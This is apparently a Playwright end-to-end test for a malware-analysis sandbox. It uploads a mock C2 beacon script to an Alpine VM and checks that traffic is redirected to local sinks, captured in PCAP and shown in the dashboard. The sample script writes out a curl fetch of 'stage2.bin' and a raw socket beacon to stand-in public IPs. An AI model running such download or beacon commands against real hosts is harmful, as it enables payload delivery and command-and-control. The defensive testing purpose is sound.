/**
 * Wave 32 Live QEMU Alpine Verification:
 *  1. Detonates `w32_c2_beacon.sh` connecting directly to hardcoded public IPs WITHOUT DNS:
 *     - HTTP GET `http://198.51.100.77/stage2.bin` -> redirected by guest iptables DNAT -> 192.168.100.2:80 -> host HttpSink (200 OK)
 *     - Raw TCP `203.0.113.99:9001` sending `BEACON|HWID=999` -> DNAT -> 192.168.100.2:4444 -> host RawC2SinkServer (`ACK|OK`)
 *  2. Asserts Cockpit top-right header shows `w32_c2_beacon.sh` (NOT `Awaiting Detonation`).
 *  3. Asserts `transparent_nat: true`, HTTP 200 payload inside guest, Raw C2 beacon in network_sinks, and non-empty PCAP.
 *  4. Captures `wave32_cockpit_transparent_c2.png` and `wave32_network_all_ip_captured.png` with 0 console errors.
 */
const { chromium } = require('playwright');

const BASE_URL = process.env.OPENWARE_BASE_URL || 'http://127.0.0.1:8000';
const ARTIFACT_DIR =
  '/home/kripy/.gemini/antigravity/brain/a6d8314a-1089-4aa7-b0e4-f75802fcf705';

(async () => {
  const browser = await chromium.launch({
    executablePath: '/usr/bin/chromium',
    headless: true,
    args: ['--no-sandbox', '--disable-dev-shm-usage'],
  });
  const context = await browser.newContext({ viewport: { width: 1440, height: 900 } });
  const page = await context.newPage();

  const consoleErrors = [];
  const pageErrors = [];
  page.on('console', (msg) => {
    if (msg.type() === 'error') consoleErrors.push(msg.text());
  });
  page.on('pageerror', (err) => pageErrors.push(err.message));

  let sessionId = null;

  try {
    const sampleScript = [
      '#!/bin/sh',
      'curl -i -s --connect-timeout 4 http://198.51.100.77/stage2.bin > /tmp/.w32_http_reply 2>&1 || true',
      'python3 -c \'import socket; s=socket.socket(); s.settimeout(4.0); s.connect(("203.0.113.99", 9001)); s.sendall(b"BEACON|HWID=999\\n"); resp=s.recv(128); open("/tmp/.w32_c2_reply","wb").write(resp); s.close()\' 2>/dev/null || true',
      '',
    ].join('\n');

    const detRes = await page.request.post(`${BASE_URL}/api/v1/sessions/detonate`, {
      multipart: {
        file: {
          name: 'w32_c2_beacon.sh',
          mimeType: 'text/x-shellscript',
          buffer: Buffer.from(sampleScript, 'utf8'),
        },
        os_profile: 'linux_alpine',
        timeout_seconds: '180',
      },
    });
    if (!detRes.ok()) {
      throw new Error(`POST /detonate failed: ${detRes.status()} ${await detRes.text()}`);
    }
    const detData = await detRes.json();
    sessionId = detData.session_id || detData.session?.session_id;
    console.log(`[Wave32] Detonated real Alpine session ${sessionId}`);

    let events = [];
    let sinks = [];
    let readyNat = false;
    let httpOk = false;
    let rawBeaconOk = false;

    for (let i = 0; i < 35; i++) {
      const evRes = await page.request.get(`${BASE_URL}/api/v1/sessions/${sessionId}/events/history`);
      if (evRes.ok()) {
        const body = await evRes.json();
        events = Array.isArray(body) ? body : body.events || [];
        readyNat = events.some(
          (e) =>
            (e.action === 'status' || e.action === 'ready') &&
            e.target?.details?.transparent_nat === true
        );
      }

      const sinksRes = await page.request.get(`${BASE_URL}/api/v1/sessions/${sessionId}/network_sinks`);
      if (sinksRes.ok()) {
        const sBody = await sinksRes.json();
        sinks = Array.isArray(sBody) ? sBody : sBody.network_sinks || [];
        httpOk = sinks.some(
          (s) =>
            String(s.request || s.path || '').includes('stage2.bin') &&
            String(s.status || '').toLowerCase() !== 'blocked'
        );
        rawBeaconOk = sinks.some((s) =>
          String(s.request || s.request_body || '').includes('BEACON|HWID=999')
        );
      }

      if (readyNat && httpOk && rawBeaconOk) break;
      await page.waitForTimeout(1000);
    }

    // Verify guest-side HTTP 200 and ACK|OK replies directly via VM exec
    const guestReplyRes = await page.request.post(`${BASE_URL}/api/v1/sessions/${sessionId}/control`, {
      data: {
        action: 'exec',
        command: 'echo "===HTTP===" && head -n 5 /tmp/.w32_http_reply && echo "===C2===" && cat /tmp/.w32_c2_reply && echo "===NAT===" && iptables -t nat -S OUTPUT',
      },
    });
    const guestReplyJson = guestReplyRes.ok() ? await guestReplyRes.json() : {};
    const guestStdout = String(guestReplyJson.stdout || '');

    // Verify capture.pcap downloaded cleanly (>24B header + captured frames)
    const pcapRes = await page.request.get(`${BASE_URL}/api/v1/sessions/${sessionId}/pcap`);
    const pcapBytes = pcapRes.ok() ? (await pcapRes.body()).length : 0;

    console.log(
      JSON.stringify(
        {
          readyNat,
          httpOk,
          rawBeaconOk,
          pcapBytes,
          sinkCount: sinks.length,
          sinksSummary: sinks.map((s) => ({
            id: s.id,
            type: s.type,
            status: s.status,
            request: s.request,
            path: s.path,
            response: s.response,
          })),
          guestStdoutPreview: guestStdout.slice(0, 700),
        },
        null,
        2
      )
    );

    if (!readyNat) {
      throw new Error('Guest transparent NAT (iptables OUTPUT DNAT) did not report active!');
    }
    if (!httpOk || !guestStdout.includes('200 OK')) {
      throw new Error(`Expected guest HTTP 198.51.100.77/stage2.bin to receive 200 OK from http_sink. stdout=${guestStdout}`);
    }
    if (!rawBeaconOk || !guestStdout.includes('ACK|OK')) {
      throw new Error(`Expected RawC2SinkServer to receive BEACON|HWID=999 and return ACK|OK. stdout=${guestStdout}`);
    }
    if (pcapBytes <= 24) {
      throw new Error(`Expected non-empty capture.pcap (>24 bytes), got ${pcapBytes}`);
    }

    // Navigate directly to /sandbox?session=... (no prior UI modal state!) to test header sample name sync
    await page.goto(`${BASE_URL}/sandbox?session=${sessionId}`, { waitUntil: 'domcontentloaded' });
    await page.waitForFunction(
      () => document.body.innerText.includes('w32_c2_beacon.sh'),
      { timeout: 15000 }
    );
    await page.waitForTimeout(1200);

    const headerText = await page.evaluate(() => {
      const h = document.querySelector('.cockpit-right-deck')?.innerText || '';
      return h.split('\n').slice(0, 4).join(' | ');
    });
    console.log(`[Wave32] Cockpit right-deck header: ${headerText}`);
    if (headerText.includes('Awaiting Detonation')) {
      throw new Error(`Cockpit header still shows Awaiting Detonation: ${headerText}`);
    }

    await page.screenshot({ path: `${ARTIFACT_DIR}/wave32_cockpit_transparent_c2.png` });

    // Switch lower telemetry deck to Connections and right deck to Network tab to capture all-IP capture view
    const connSubBtn = page.locator('button:has-text("Connections")').first();
    if (await connSubBtn.isVisible()) {
      await connSubBtn.click();
    }
    const rightNetTab = page.locator('.cockpit-right-deck button:has-text("Network")').first();
    if (await rightNetTab.isVisible()) {
      await rightNetTab.click();
    }
    await page.waitForTimeout(600);
    await page.screenshot({ path: `${ARTIFACT_DIR}/wave32_network_all_ip_captured.png` });

    if (consoleErrors.length > 0 || pageErrors.length > 0) {
      throw new Error(`Browser errors detected: console=${consoleErrors.join('|')} page=${pageErrors.join('|')}`);
    }
    console.log('[Wave32] ALL LIVE TRANSPARENT C2 + HEADER SYNC ASSERTIONS PASSED! consoleErrors=0');
  } finally {
    if (sessionId) {
      try {
        await page.request.delete(`${BASE_URL}/api/v1/sessions/${sessionId}`);
        console.log(`[Wave32] Terminated live session ${sessionId}`);
      } catch {}
    }
    await browser.close();
  }
})();
